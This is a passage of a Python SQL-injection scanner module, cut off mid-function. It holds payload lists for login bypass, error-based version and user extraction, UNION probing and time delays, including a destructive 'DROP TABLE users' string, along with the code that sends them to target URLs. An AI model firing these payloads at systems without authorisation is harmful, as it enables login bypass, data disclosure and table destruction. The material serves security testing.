
import argparse
import requests
import time
import sys
import os
import re
import html
import random
import string
import urllib.parse
import difflib
from bs4 import BeautifulSoup
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
from typing import Dict, List, Tuple

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from colors import vuln, warn, info

VERBOSE = False
REQUEST_TIMEOUT = 10
DELAY_BETWEEN_REQUESTS = 0.2
TIME_THRESHOLD = 4.5
UNIQUE_MARKER = ''.join(random.choices(string.ascii_uppercase + string.digits, k=16))

CONFIRMED_FINDINGS = []


def _record_finding(url_template, param, payload, details, kind="SQLi"):
    CONFIRMED_FINDINGS.append({
        "module": "SQLi" if kind != "Login Bypass" else "SQLi",
        "technique": kind,
        "url": url_template,
        "param": param,
        "payload": payload,
        "details": list(details),
    })


def _extract_payload(details, fallback_reasons=None):
    search_in = list(details) + list(fallback_reasons or [])
    for text in search_in:
        m = re.search(r'payload:\s*([^)\]]+)[)\]]?', text)
        if m:
            return m.group(1).strip()
        m = re.search(r'with payload \[([^\]]+)\]', text)
        if m:
            return m.group(1).strip()
    return "see details"

DETECTION_PAYLOADS = [
    "1 OR 1=1 -- -",
    "1 OR 1=2 -- -",
    "1 AND 1=1 -- -",
    "1 AND 1=2 -- -",
    "'", "''", "\"", "1'",
    "' OR '1'='1", "' OR '1'='1' -- ", "' OR '1'='1' #", "' OR '1'='1' /*",
    "1' AND '1'='2", "' AND '1'='2' -- ",
    "1' AND 1=1 -- ", "1' AND 1=2 -- ",
    "' AND SLEEP(5) -- ", "' OR SLEEP(5) -- ",
    "' WAITFOR DELAY '0:0:5' -- ", "'; WAITFOR DELAY '0:0:5' -- ",
    "' AND pg_sleep(5) -- ", "' OR pg_sleep(5) -- ",
    "' AND 1=1 -- ", "' AND 1=2 -- ",
    "' OR 1=1 -- ", "' OR 1=2 -- ",
    "1' AND '1'='1", "1' AND '1'='2",
    "1' OR '1'='1' -- ", "1' OR '1'='2' -- ",
    "' ORDER BY 1-- ", "' ORDER BY 2-- ", "' ORDER BY 3-- ",
    "' ORDER BY 4-- ", "' ORDER BY 5-- ", "' ORDER BY 6-- ",
    "' ORDER BY 7-- ", "' ORDER BY 8-- ", "' ORDER BY 9-- ",
    "' ORDER BY 10-- ",
    "' UNION SELECT NULL-- ", "' UNION SELECT NULL,NULL-- ",
    "' UNION SELECT NULL,NULL,NULL-- ",
    "' UNION SELECT NULL,NULL,NULL,NULL-- ",
    "' UNION SELECT NULL,NULL,NULL,NULL,NULL-- ",
    "')", "'))", "1' AND 1=1#", "1' AND 1=2#",
]

LOGIN_BYPASS_PAYLOADS = [
    "1 OR 1=1 -- -",
    "1 OR 1=2 -- -",
    "' OR 1=1 --",
    "' OR '1'='1' --",
    "' OR '1'='1' #",
    "' OR '1'='1' /*",
    "admin' --",
    "' OR 1=1#",
    "' OR 1=1 /*",
    "' OR 1=1 and '1'='1",
    "' UNION SELECT 'admin', 'password' --",
    "' OR 1=1 LIMIT 1 --",
    "'; DROP TABLE users --",
]

ERROR_PATTERNS = [
    r"sql syntax", r"mysql_fetch", r"warning: mysql",
    r"you have an error in your sql", r"unclosed quotation mark",
    r"quoted string not properly terminated", r"division by zero",
    r"unknown column", r"table '\w+' doesn't exist",
    r"postgresql error", r"pg_query", r"invalid input syntax",
    r"operator does not exist", r"microsoft ole db", r"odbc driver",
    r"syntax error", r"incorrect syntax near", r"ora-\d{5}",
    r"oracle error", r"sqlite3\.operationalerror", r"db2 sql error",
    r"jdbc sql exception",
]

EXTRACT_PAYLOADS = [
    "' AND extractvalue(1,concat(0x7e,version(),0x7e))-- -",
    "' AND extractvalue(1,concat(0x7e,user(),0x7e))-- -",
    "' AND updatexml(1,concat(0x7e,version()),1)-- -",
    "' AND 1=cast(version() as int)-- -",
    "' AND 1=cast(current_user as int)-- -",
    "' AND 1=convert(int,@@version)-- -",
    "' AND 1=convert(int,db_name())-- -",
    "' AND 1=ctxsys.drithsx.sn(1,(select banner from v$version where rownum=1))-- -",
]

EXTRACT_PAYLOADS_NUMERIC = [
    "1 AND extractvalue(1,concat(0x7e,version(),0x7e))-- -",
    "1 AND extractvalue(1,concat(0x7e,user(),0x7e))-- -",
    "1 AND updatexml(1,concat(0x7e,version()),1)-- -",
    "1 AND 1=cast(version() as int)-- -",
    "1 AND 1=cast(current_user as int)-- -",
    "1 AND 1=convert(int,@@version)-- -",
    "1 AND 1=convert(int,db_name())-- -",
]

UNION_MARKER_PAYLOADS = []
UNION_MARKER_PAYLOADS_NUMERIC = []
for i in range(1, 11):
    nulls = ','.join(['NULL'] * i)
    UNION_MARKER_PAYLOADS.append(f"' UNION SELECT {UNIQUE_MARKER}-- -")
    UNION_MARKER_PAYLOADS.append(f"' UNION SELECT {nulls},{UNIQUE_MARKER}-- -")
    UNION_MARKER_PAYLOADS.append(f"' UNION SELECT {UNIQUE_MARKER},{nulls}-- -")
    UNION_MARKER_PAYLOADS.append(f"' UNION SELECT {UNIQUE_MARKER}")
    UNION_MARKER_PAYLOADS.append(f"' UNION SELECT {nulls},{UNIQUE_MARKER}")

for n in range(1, 11):
    for pos in range(n):
        cols = ['1'] * n
        cols[pos] = f"'{UNIQUE_MARKER}'"
        UNION_MARKER_PAYLOADS_NUMERIC.append(f"-1 UNION SELECT {','.join(cols)}-- -")

BOOLEAN_PAIRS = [
    ("' AND 1=1-- -", "' AND 1=2-- -"),
    ("' AND 'a'='a'-- -", "' AND 'a'='b'-- -"),
    ("' OR 1=1-- -", "' OR 1=2-- -"),
]

BOOLEAN_PAIRS_NUMERIC = [
    ("1 AND 1=1-- -", "1 AND 1=2-- -"),
    ("1 OR 1=1-- -", "1 OR 1=2-- -"),
]

TIME_PAIRS = [
    ("' AND IF(1=1, SLEEP(5), 0)-- -", "' AND IF(1=2, SLEEP(5), 0)-- -"),
    ("' AND CASE WHEN 1=1 THEN pg_sleep(5) ELSE pg_sleep(0) END-- -",
     "' AND CASE WHEN 1=2 THEN pg_sleep(5) ELSE pg_sleep(0) END-- -"),
    ("' IF 1=1 WAITFOR DELAY '0:0:5'-- -",
     "' IF 1=2 WAITFOR DELAY '0:0:5'-- -"),
]

TIME_PAIRS_NUMERIC = [
    ("1 AND IF(1=1, SLEEP(5), 0)-- -", "1 AND IF(1=2, SLEEP(5), 0)-- -"),
    ("1 AND CASE WHEN 1=1 THEN pg_sleep(5) ELSE pg_sleep(0) END-- -",
     "1 AND CASE WHEN 1=2 THEN pg_sleep(5) ELSE pg_sleep(0) END-- -"),
]



DBMS_PASSIVE_SIGNATURES = [
    (r"MariaDB(?:\s+Server)?[/\s]v?(\d+\.\d+(?:\.\d+)?)", "MariaDB"),
    (r"MySQL(?:\s+Community\s+Server)?[/\s]v?(\d+\.\d+(?:\.\d+)?)", "MySQL"),
    (r"\bMySQL\b", "MySQL"),
    (r"\bMariaDB\b", "MariaDB"),
    (r"PostgreSQL[/\s]v?(\d+\.\d+(?:\.\d+)?)", "PostgreSQL"),
    (r"\bPostgreSQL\b", "PostgreSQL"),
    (r"Microsoft SQL Server\s*(\d{4})?", "Microsoft SQL Server"),
    (r"\bSQLite[/\s]v?(\d+\.\d+(?:\.\d+)?)", "SQLite"),
    (r"\bSQLite\b", "SQLite"),
    (r"Oracle Database\s*(\d+g?)?", "Oracle"),
    (r"\bOracle\b(?!\s+Corporation)", "Oracle"),
    (r"\bIBM Db2\b", "IBM Db2"),
    (r"\bSAP HANA\b", "SAP HANA"),
    (r"\bFirebird\b", "Firebird"),
]

_PASSIVE_DBMS_SEEN = set()


def passive_dbms_fingerprint(url_template, resp):
    haystacks = [f"{k}: {v}" for k, v in resp.headers.items()]
    haystacks.extend(f"{c.name}={c.value}" for c in resp.cookies)
    haystacks.append(resp.text)
    combined = "\n".join(haystacks)

    for pattern, dbms in DBMS_PASSIVE_SIGNATURES:
        m = re.search(pattern, combined, re.IGNORECASE)
        if not m:
            continue
        version = m.group(1) if m.groups() and m.lastindex else None
        evidence = m.group(0).strip()
        key = (url_template, dbms, version or "Unknown")
        if key in _PASSIVE_DBMS_SEEN:
            return None
        _PASSIVE_DBMS_SEEN.add(key)
        finding = {
            "module": "Information Disclosure",
            "category": "Database Information Disclosure",
            "technique": "Passive DBMS Fingerprint",
            "url": url_template,
            "param": None,
            "payload": "N/A (passive)",
            "dbms": dbms,
            "version": version or "Unknown",
            "evidence": evidence,
            "details": [f"Database Information Disclosure: {dbms} {version or 'Unknown'} (evidence: '{evidence}')"],
        }
        CONFIRMED_FINDINGS.append(finding)
        print(warn(f"[INFO-DISCLOSURE] {dbms} {version or 'Unknown'} passively exposed on {url_template} (evidence: '{evidence}')"))
        return finding
    return None



ERROR_PAYLOADS = [
    "'",
    '"',
    "`",

    "')",
    '")',
    "'))",
    '"))',

    "';",
    '";',

    "'--",
    '"--',
    "'))--",
    '"))--',

    "'#",
    "')#",
    '")#',
    "'))#",
    '"))#',
]

SQL_ERROR_SIGNATURES = {
    "MySQL": [
        "you have an error in your sql syntax",
        "warning: mysql_",
        "mysql_fetch_array()",
        "mysql_fetch_assoc()",
        "mysql_num_rows()",
        "mysqli_query()",
        "mysqli_fetch_array()",
    ],

    "MariaDB": [
        "you have an error in your sql syntax",
        "warning: mysql_",
        "mysqli_query()",
        "mysqli_fetch_array()",
    ],

    "PostgreSQL": [
        "syntax error at or near",
        "unterminated quoted string",
        "pg_query(): query failed",
        "pg_exec(): query failed",
    ],

    "Microsoft SQL Server": [
        "unclosed quotation mark after the character string",
        "incorrect syntax near",
        "[microsoft][odbc sql server driver]",
    ],

    "Oracle": [
        "ora-00917: missing comma",
        "ora-00933: sql command not properly ended",
        "ora-00936: missing expression",
        "ora-01756: quoted string not properly terminated",
        "ora-00921: unexpected end of sql command",
    ],

    "SQLite": [
        "sqlite error: near",
        "sqlite3.operationalerror:",
        "unrecognized token:",
        'near "": syntax error',
    ],

    "IBM Db2": [
        "sqlcode=-",
        "sqlstate=42",
        "db2 sql error:",
    ],

    "Microsoft Access": [
        "microsoft jet database engine error",
        "syntax error in query expression",
        "too few parameters. expected",
    ],

    "Firebird": [
        "dynamic sql error",
        "sql error code = -",
        "isc_sqlcode",
    ],

    "SAP HANA": [
        "sap dbtech jdbc: [",
        "sap dbtech jdbc",
    ],
}


def error_based_sqli_scan(url_template, param, session, baseline_values):
    for payload in ERROR_PAYLOADS:
        test_values = baseline_values.copy()
        test_values[param] = payload
        test_url = build_url_with_params(url_template, test_values)
        try:
            resp = session.get(test_url, timeout=REQUEST_TIMEOUT)
        except Exception:
            time.sleep(DELAY_BETWEEN_REQUESTS)
            continue
        text_lower = resp.text.lower()
        for dbms, signatures in SQL_ERROR_SIGNATURES.items():
            for sig in signatures:
                if sig in text_lower:
                    finding = {
                        "module": "SQLi",
                        "technique": "Error-Based SQLi",
                        "url": url_template,
                        "param": param,
                        "payload": payload,
                        "dbms": dbms,
                        "signature": sig,
                        "details": [
                            f"Possible SQL Injection (Error-Based): {dbms} error signature "
                            f"'{sig}' matched with payload [{payload}]"
                        ],
                    }
                    CONFIRMED_FINDINGS.append(finding)
                    print(vuln(
                        f"[CONFIRMED] Error-Based SQLi on {url_template} param={param} "
                        f"(dbms={dbms}, payload={payload})"
                    ))
                    return finding
        vprint(f"      [error-based] no signature for payload [{payload}]")
        time.sleep(DELAY_BETWEEN_REQUESTS)
    return None



TIME_BASED_PAYLOADS = [
    "' AND SLEEP(5)-- ",
    "' AND SLEEP(10)-- ",
    "' OR SLEEP(5)-- ",
    "' OR SLEEP(10)-- ",
    "1 AND SLEEP(5)-- ",
    "1 AND SLEEP(10)-- ",

    "' AND pg_sleep(5)-- ",
    "' AND pg_sleep(10)-- ",
    "' OR pg_sleep(5)-- ",
    "' OR pg_sleep(10)-- ",
    "1 AND pg_sleep(5)-- ",
    "1 AND pg_sleep(10)-- ",

    "'; WAITFOR DELAY '00:00:05'-- ",
    "'; WAITFOR DELAY '00:00:10'-- ",
    "1; WAITFOR DELAY '00:00:05'-- ",
    "1; WAITFOR DELAY '00:00:10'-- ",

    "' AND DBMS_PIPE.RECEIVE_MESSAGE('x',5)=0-- ",
    "' AND DBMS_PIPE.RECEIVE_MESSAGE('x',10)=0-- ",
    "' OR DBMS_PIPE.RECEIVE_MESSAGE('x',5)=0-- ",
    "' OR DBMS_PIPE.RECEIVE_MESSAGE('x',10)=0-- ",

]


def _measure_baseline_timing(url_template, session, baseline_values, samples=5):
    baseline_url = build_url_with_params(url_template, baseline_values)
    times = []
    for _ in range(samples):
        try:
            start = time.time()
            session.get(baseline_url, timeout=REQUEST_TIMEOUT)
            times.append(time.time() - start)
        except Exception:
            pass
        time.sleep(DELAY_BETWEEN_REQUESTS)
    if not times:
        return None
    return sum(times) / len(times)


def time_based_blind_scan(url_template, param, session, baseline_values):
    baseline_time = _measure_baseline_timing(url_template, session, baseline_values)
    if baseline_time is None:
        return None
    vprint(f"      [time-based] baseline avg over 5 requests: {baseline_time:.2f}s")

    for payload in TIME_BASED_PAYLOADS:
        test_values = baseline_values.copy()
        test_values[param] = payload
        test_url = build_url_with_params(url_template, test_values)
        try:
            start = time.time()
            session.get(test_url, timeout=REQUEST_TIMEOUT + 12)
            response_time = time.time() - start
        except requests.exceptions.Timeout:
            response_time = REQUEST_TIMEOUT + 12
        except Exception:
            time.sleep(DELAY_BETWEEN_REQUESTS)
            continue

        observed_delay = response_time - baseline_time
        if observed_delay >= TIME_THRESHOLD:
            try:
                start2 = time.time()
                session.get(test_url, timeout=REQUEST_TIMEOUT + 12)
                response_time2 = time.time() - start2
            except requests.exceptions.Timeout:
                response_time2 = REQUEST_TIMEOUT + 12
            except Exception:
                response_time2 = 0
            observed_delay2 = response_time2 - baseline_time

            if observed_delay2 >= TIME_THRESHOLD:
                finding = {
                    "module": "SQLi",
                    "technique": "Time-Based Blind SQLi",
                    "url": url_template,
                    "param": param,
                    "payload": payload,
                    "baseline_time": round(baseline_time, 2),
                    "response_time": round(response_time, 2),
                    "observed_delay": round(observed_delay, 2),
                    "details": [
                        f"Possible Time-Based Blind SQLi: observed delay {observed_delay:.2f}s "
                        f"(baseline {baseline_time:.2f}s), confirmed on retest "
                        f"({observed_delay2:.2f}s delay) with payload [{payload}]"
                    ],
                }
                CONFIRMED_FINDINGS.append(finding)
                print(vuln(
                    f"[CONFIRMED] Time-Based Blind SQLi on {url_template} param={param} "
                    f"(delay {observed_delay:.2f}s, payload={payload})"
                ))
                return finding
        vprint(f"      [time-based] payload [{payload}] delay={observed_delay:.2f}s (not significant)")
        time.sleep(DELAY_BETWEEN_REQUESTS)
    return None



UNION_COLUMN_PAYLOADS = [
    "' UNION SELECT NULL-- ",
    "' UNION SELECT NULL,NULL-- ",
    "' UNION SELECT NULL,NULL,NULL-- ",
    "' UNION SELECT NULL,NULL,NULL,NULL-- ",
    "' UNION SELECT NULL,NULL,NULL,NULL,NULL-- ",
]

UNION_COLUMN_PAYLOADS_NUMERIC = [
    f"-1 UNION SELECT {','.join(['1'] * n)}-- "
    for n in range(1, 11)
]


def _marker_reflected(text, marker, payload):
    stripped = text.replace(payload, "").replace(_jinja_style_escape(payload), "")
    return marker in stripped


def _find_union_column_count(url_template, param, session, baseline_values, baseline_resp, payload_list):
    baseline_len = len(baseline_resp.text)
    for i, payload in enumerate(payload_list, 1):
        test_values = baseline_values.copy()
        test_values[param] = payload
        test_url = build_url_with_params(url_template, test_values)
        try:
            resp = session.get(test_url, timeout=REQUEST_TIMEOUT)
        except Exception:
            time.sleep(DELAY_BETWEEN_REQUESTS)
            continue

        text_lower = resp.text.lower()
        has_sql_error = any(
            sig in text_lower
            for sigs in SQL_ERROR_SIGNATURES.values()
            for sig in sigs
        )
        size_ok = abs(len(resp.text) - baseline_len) < max(300, baseline_len * 0.5)
        if not has_sql_error and resp.status_code == baseline_resp.status_code and size_ok:
            vprint(f"      [union-based] column count candidate: {i} (payload: {payload})")
            return i
        vprint(f"      [union-based] {i} column(s) -> no match (payload: {payload})")
        time.sleep(DELAY_BETWEEN_REQUESTS)
    return None


def _verify_union_marker_column(url_template, param, session, baseline_values, column_count, numeric_context):
    marker = f"UNIONTEST{UNIQUE_MARKER[:10]}"
    filler = "1" if numeric_context else "NULL"
    prefix = "-1 " if numeric_context else "' "
    for pos in range(column_count):
        cols = [filler] * column_count
        cols[pos] = f"'{marker}'"
        payload = f"{prefix}UNION SELECT {','.join(cols)}-- "
        test_values = baseline_values.copy()
        test_values[param] = payload
        test_url = build_url_with_params(url_template, test_values)
        try:
            resp = session.get(test_url, timeout=REQUEST_TIMEOUT)
        except Exception:
            time.sleep(DELAY_BETWEEN_REQUESTS)
            continue

        if _marker_reflected(resp.text, marker, payload):
            return pos, payload, marker
        time.sleep(DELAY_BETWEEN_REQUESTS)
    return None


def union_based_scan(url_template, param, session, baseline_values, baseline_resp):
    for numeric_context, payload_list in (
        (False, UNION_COLUMN_PAYLOADS),
        (True, UNION_COLUMN_PAYLOADS_NUMERIC),
    ):
        column_count = _find_union_column_count(
            url_template, param, session, baseline_values, baseline_resp, payload_list
        )
        if column_count is None:
            continue

        result = _verify_union_marker_column(
            url_template, param, session, baseline_values, column_count, numeric_context
        )
        if result is None:
            continue
        pos, payload, marker = result
        finding = {
            "module": "SQLi",
            "technique": "Union-Based SQLi",
            "url": url_template,
            "param": param,
            "payload": payload,
            "column_count": column_count,
            "reflected_column": pos + 1,
            "marker": marker,
            "details": [
                f"Possible Union-Based SQLi: marker reflected in column {pos + 1} "
                f"of {column_count} with payload [{payload}]"
            ],
        }
        CONFIRMED_FINDINGS.append(finding)
        print(vuln(
            f"[CONFIRMED] Union-Based SQLi on {url_template} param={param} "
            f"(columns={column_count}, reflected_column={pos + 1})"
        ))
        return finding
    return None



BOOLEAN_TRUE_FALSE_PAIRS = [
    ("' AND '1'='1", "' AND '1'='2"),
    ("' OR '1'='1", "' OR '1'='2"),
    ("1 AND 1=1", "1 AND 1=2"),
]

_DYNAMIC_CONTENT_PATTERNS = [
    re.compile(r'name=["\'][^"\']*csrf[^"\']*["\'][^>]*value=["\'][^"\']*["\']', re.IGNORECASE),
    re.compile(r'\b[0-9a-f]{16,64}\b', re.IGNORECASE),
    re.compile(r'\b\d{10,13}\b'),
]


def _normalize_dynamic_content(text):
    normalized = text
    for pat in _DYNAMIC_CONTENT_PATTERNS:
        normalized = pat.sub("__DYNAMIC__", normalized)
    return strip_whitespace(normalized)


def boolean_based_blind_scan(url_template, param, session, baseline_values, samples=5):
    baseline_url = build_url_with_params(url_template, baseline_values)
    baseline_texts = []
    for _ in range(samples):
        try:
            resp = session.get(baseline_url, timeout=REQUEST_TIMEOUT)
            baseline_texts.append(_normalize_dynamic_content(resp.text))
        except Exception:
            pass
        time.sleep(DELAY_BETWEEN_REQUESTS)

    if not baseline_texts:
        return None

    baseline_norm = baseline_texts[0]
    baseline_self_similarity = (
        min(content_similarity(baseline_norm, t) for t in baseline_texts)
        if len(baseline_texts) > 1 else 1.0
    )
    vprint(f"      [boolean-based] baseline self-similarity over {len(baseline_texts)} requests: {baseline_self_similarity:.2f}")

    for true_payload, false_payload in BOOLEAN_TRUE_FALSE_PAIRS:
        attempts = []
        for _ in range(2):
            true_values = baseline_values.copy()
            true_values[param] = true_payload
            false_values = baseline_values.copy()
            false_values[param] = false_payload
            true_url = build_url_with_params(url_template, true_values)
            false_url = build_url_with_params(url_template, false_values)
            try:
                resp_true = session.get(true_url, timeout=REQUEST_TIMEOUT)
                resp_false = session.get(false_url, timeout=REQUEST_TIMEOUT)
            except Exception:
                attempts = []
                break
            true_norm = _normalize_dynamic_content(resp_true.text)
            false_norm = _normalize_dynamic_content(resp_false.text)
            attempts.append((
                content_similarity(baseline_norm, true_norm),
                content_similarity(baseline_norm, false_norm),
            ))
            time.sleep(DELAY_BETWEEN_REQUESTS)

        if len(attempts) < 2:
            continue

        consistent = all(
            true_sim >= 0.90 and false_sim < 0.85 and (true_sim - false_sim) > 0.08
            for true_sim, false_sim in attempts
        )
        if consistent:
            true_sim, false_sim = attempts[-1]
            finding = {
                "module": "SQLi",
                "technique": "Boolean-Based Blind SQLi",
                "url": url_template,
                "param": param,
                "true_payload": true_payload,
                "false_payload": false_payload,
                "payload": true_payload,
                "baseline_similarity": round(baseline_self_similarity, 2),
                "true_similarity": round(true_sim, 2),
                "false_similarity": round(false_sim, 2),
                "details": [
                    f"Possible Boolean-Based Blind SQLi: TRUE payload matches baseline "
                    f"(similarity {true_sim:.2f}) while FALSE payload diverges "
                    f"(similarity {false_sim:.2f}), consistent over 2 repeats "
                    f"(true: {true_payload}, false: {false_payload})"
                ],
            }
            CONFIRMED_FINDINGS.append(finding)
            print(vuln(f"[CONFIRMED] Boolean-Based Blind SQLi on {url_template} param={param}"))
            return finding
    return None



def run_normal_sqli_detection(url_template, param, session, baseline_values, baseline_resp):
    if error_based_sqli_scan(url_template, param, session, baseline_values):
        return
    if time_based_blind_scan(url_template, param, session, baseline_values):
        return
    if union_based_scan(url_template, param, session, baseline_values, baseline_resp):
        return
    boolean_based_blind_scan(url_template, param, session, baseline_values)


def vprint(*args, **kwargs):
    if VERBOSE:
        print(*args, **kwargs)

def build_url_with_params(url_template: str, param_values: Dict[str, str]) -> str:
    parsed = urlparse(url_template)
    query_dict = parse_qs(parsed.query, keep_blank_values=True)
    new_query = {}
    for key, val_list in query_dict.items():
        new_vals = []
        for v in val_list:
            if v == "FUZZ":
                new_vals.append(param_values.get(key, "1"))
            else:
                new_vals.append(v)
        new_query[key] = new_vals
    new_query_str = urlencode(new_query, doseq=True, quote_via=urllib.parse.quote)
    return urlunparse(parsed._replace(query=new_query_str))

def check_error_pattern(text: str) -> bool:
    return any(re.search(p, text, re.IGNORECASE) for p in ERROR_PATTERNS)

def check_extraction(text: str) -> bool:
    patterns = [r'\d+\.\d+\.\d+', r'MySQL', r'MariaDB', r'PostgreSQL',
                r'Microsoft SQL Server', r'Oracle Database', r'SQLite',
                r'root@localhost', r'user@']
    return any(re.search(p, text, re.IGNORECASE) for p in patterns)

def _jinja_style_escape(s: str) -> str:
    return (
        s.replace("&", "&amp;")
         .replace(">", "&gt;")
         .replace("<", "&lt;")
         .replace("'", "&#39;")
         .replace('"', "&#34;")
    )


def check_union_marker(text: str, payload: str = None) -> bool:
    if payload:
        text = text.replace(payload, "")
        text = text.replace(_jinja_style_escape(payload), "")
    return UNIQUE_MARKER in text

def strip_whitespace(text: str) -> str:
    return re.sub(r'\s+', ' ', text).strip()

def content_similarity(a: str, b: str) -> float:
    return difflib.SequenceMatcher(None, a, b).ratio()

def has_login_form(html: str) -> bool:
    soup = BeautifulSoup(html, 'html.parser')
    forms = soup.find_all('form')
    for form in forms:
        if form.find('input', {'type': 'password'}):
            return True
    if re.search(r'<input[^>]*type=["\']password["\'][^>]*>', html, re.IGNORECASE):
        return True
    return False

def has_session_cookie(resp: requests.Response) -> bool:
    for cookie in resp.cookies:
        name = cookie.name.lower()
        if any(kw in name for kw in ['session', 'sid', 'phpsessid', 'jsessionid', 'token', 'auth']):
            return True
    return False


def evaluate_login_response(resp: requests.Response, baseline_resp: requests.Response) -> Tuple[bool, Dict]:
    signals = {
        'error': False,
        'login_error': False,
        'status_change': False,
        'length_change': False,
        'length_diff': 0,
        'similarity': 1.0,
        'form_present': True,
        'cookie_present': False,
        'redirect': False,
        'new_keyword': False,
        'new_keyword_list': [],
    }

    if check_error_pattern(resp.text):
        signals['error'] = True
        return False, signals

    login_error_terms = ['invalid', 'incorrect', 'wrong', 'failed', 'error']
    if any(kw in resp.text.lower() for kw in login_error_terms):
        signals['login_error'] = True
        return False, signals

    if resp.status_code != baseline_resp.status_code:
        signals['status_change'] = True

    if resp.status_code == 302:
        location = resp.headers.get('Location', '')
        if location and 'login' not in location.lower():
            signals['redirect'] = True
            return True, signals

    len_diff = abs(len(resp.text) - len(baseline_resp.text))
    signals['length_diff'] = len_diff
    if len_diff > 30:
        signals['length_change'] = True

    sim = content_similarity(baseline_resp.text, resp.text)
    signals['similarity'] = sim

    baseline_has_form = has_login_form(baseline_resp.text)
    current_has_form = has_login_form(resp.text)
    signals['form_present'] = current_has_form
    form_disappeared = baseline_has_form and not current_has_form

    signals['cookie_present'] = has_session_cookie(resp)

    baseline_lower = baseline_resp.text.lower()
    text_lower = resp.text.lower()
    auth_keywords = ['logout', 'dashboard', 'welcome', 'my account', 'profile']
    new_keywords = [kw for kw in auth_keywords if kw in text_lower and kw not in baseline_lower]
    if new_keywords:
        signals['new_keyword'] = True
        signals['new_keyword_list'] = new_keywords

    weak_count = 0
    if signals['cookie_present']:
        weak_count += 1
    if signals['length_change']:
        weak_count += 1
    if signals['similarity'] < 0.90:
        weak_count += 1
    if signals['new_keyword']:
        weak_count += 1
    if signals['status_change']:
        weak_count += 1

    if form_disappeared and weak_count >= 2:
        return True, signals

    return False, signals


def confirm_bypass(session, url_template, test_values, baseline_resp, payload) -> Tuple[bool, List[str]]:
    test_url = build_url_with_params(url_template, test_values)
    passed = 0
    details = []
    for attempt in range(3):
        try:
            resp = session.get(test_url, timeout=REQUEST_TIMEOUT)
            success, _ = evaluate_login_response(resp, baseline_resp)
            if success:
                passed += 1
                details.append(f"Attempt {attempt+1}: PASS")
            else:
                details.append(f"Attempt {attempt+1}: FAIL")
            time.sleep(0.5)
        except Exception as e:
            details.append(f"Attempt {attempt+1}: ERROR ({e})")
    return passed >= 3, details

def boolean_differential_confirmation(session, url_template, param, baseline_values, baseline_resp):
    pairs_to_try = [
        ("1 OR 1=1 -- -", "1 OR 1=2 -- -"),
        ("' OR '1'='1' -- -", "' OR '1'='2' -- -"),
    ]
    for true_payload, false_payload in pairs_to_try:
        values_true = baseline_values.copy()
        values_true[param] = true_payload
        values_false = baseline_values.copy()
        values_false[param] = false_payload
        url_true = build_url_with_params(url_template, values_true)
        url_false = build_url_with_params(url_template, values_false)
        try:
            resp_true = session.get(url_true, timeout=REQUEST_TIMEOUT)
            resp_false = session.get(url_false, timeout=REQUEST_TIMEOUT)
            if resp_true.status_code != resp_false.status_code:
                return True, f"status differs ({resp_true.status_code} vs {resp_false.status_code}) [{true_payload}]"
            len_diff = abs(len(resp_true.text) - len(resp_false.text))
            if len_diff > 50:
                return True, f"length differs by {len_diff} bytes [{true_payload}]"
            sim = content_similarity(resp_true.text, resp_false.text)
            if sim < 0.90:
                return True, f"content similarity {sim:.2f} [{true_payload}]"
            if has_session_cookie(resp_true) != has_session_cookie(resp_false):
                return True, f"session cookie presence differs [{true_payload}]"
            if has_login_form(resp_true.text) != has_login_form(resp_false.text):
                return True, f"login form presence differs [{true_payload}]"
        except Exception as e:
            continue
    return False, "no significant difference"

def run_sqli_confirmation(url_template, param, session, baseline_values, baseline_stripped, baseline_resp):
    confirmed = False
    details = []
    vprint("[CONF] Error‑based extraction...")
    for payload in EXTRACT_PAYLOADS + EXTRACT_PAYLOADS_NUMERIC:
        test_values = baseline_values.copy()
        test_values[param] = payload
        test_url = build_url_with_params(url_template, test_values)
        try:
            resp = session.get(test_url, timeout=REQUEST_TIMEOUT)
            if check_extraction(resp.text):
                confirmed = True
                details.append(f"ERROR-EXTRACT: version/user leaked with payload [{payload}]")
                vprint(f"      [+] CONFIRMED via error extraction")
                break
        except:
            pass
        time.sleep(DELAY_BETWEEN_REQUESTS)
    if not confirmed:
        vprint("[CONF] Union marker reflection...")
        for payload in UNION_MARKER_PAYLOADS + UNION_MARKER_PAYLOADS_NUMERIC:
            test_values = baseline_values.copy()
            test_values[param] = payload
            test_url = build_url_with_params(url_template, test_values)
            try:
                resp = session.get(test_url, timeout=REQUEST_TIMEOUT)
                if check_union_marker(resp.text, payload):
                    confirmed = True
                    details.append(f"UNION-MARKER: '{UNIQUE_MARKER}' reflected with payload [{payload}]")
                    vprint(f"      [+] CONFIRMED via union marker")
                    break
            except:
                pass
            time.sleep(DELAY_BETWEEN_REQUESTS)
    if not confirmed:
        vprint("[CONF] Boolean differential...")
        for true_payload, false_payload in BOOLEAN_PAIRS + BOOLEAN_PAIRS_NUMERIC:
            true_values = baseline_values.copy()
            true_values[param] = true_payload
            false_values = baseline_values.copy()
            false_values[param] = false_payload
            true_url = build_url_with_params(url_template, true_values)
            false_url = build_url_with_params(url_template, false_values)
            try:
                resp_true = session.get(true_url, timeout=REQUEST_TIMEOUT)
                resp_false = session.get(false_url, timeout=REQUEST_TIMEOUT)
                is_bool, reason = boolean_differential(resp_true, resp_false, baseline_stripped)
                if is_bool:
                    confirmed = True
                    details.append(f"BOOLEAN: {reason} (true: {true_payload}, false: {false_payload})")
                    vprint(f"      [+] CONFIRMED via boolean differential")
                    break
            except:
                pass
            time.sleep(DELAY_BETWEEN_REQUESTS)
    if not confirmed:
        vprint("[CONF] Conditional time‑based...")
        for true_payload, false_payload in TIME_PAIRS + TIME_PAIRS_NUMERIC:
            is_time, reason = time_differential(session, url_template, param,
                                                true_payload, false_payload,
                                                baseline_values)
            if is_time:
                confirmed = True
                details.append(f"TIME-BASED: {reason}")
                vprint(f"      [+] CONFIRMED via time‑based")
                break
    return confirmed, details

def boolean_differential(resp_true, resp_false, baseline_stripped):
    if resp_true.status_code != resp_false.status_code:
        return True, f"status differs ({resp_true.status_code} vs {resp_false.status_code})"

    true_stripped = strip_whitespace(resp_true.text)
    false_stripped = strip_whitespace(resp_false.text)

    true_false_diff = abs(len(true_stripped) - len(false_stripped))
    if true_false_diff > 40:
        sim = content_similarity(true_stripped, false_stripped)
        if sim < 0.95:
            return True, f"true/false responses differ ({true_false_diff} bytes, similarity {sim:.2f})"

    if baseline_stripped:
        len_base = len(baseline_stripped)
        len_true = len(true_stripped)
        len_false = len(false_stripped)
        if len_base > 0:
            true_ratio = abs(len_true - len_base) / len_base
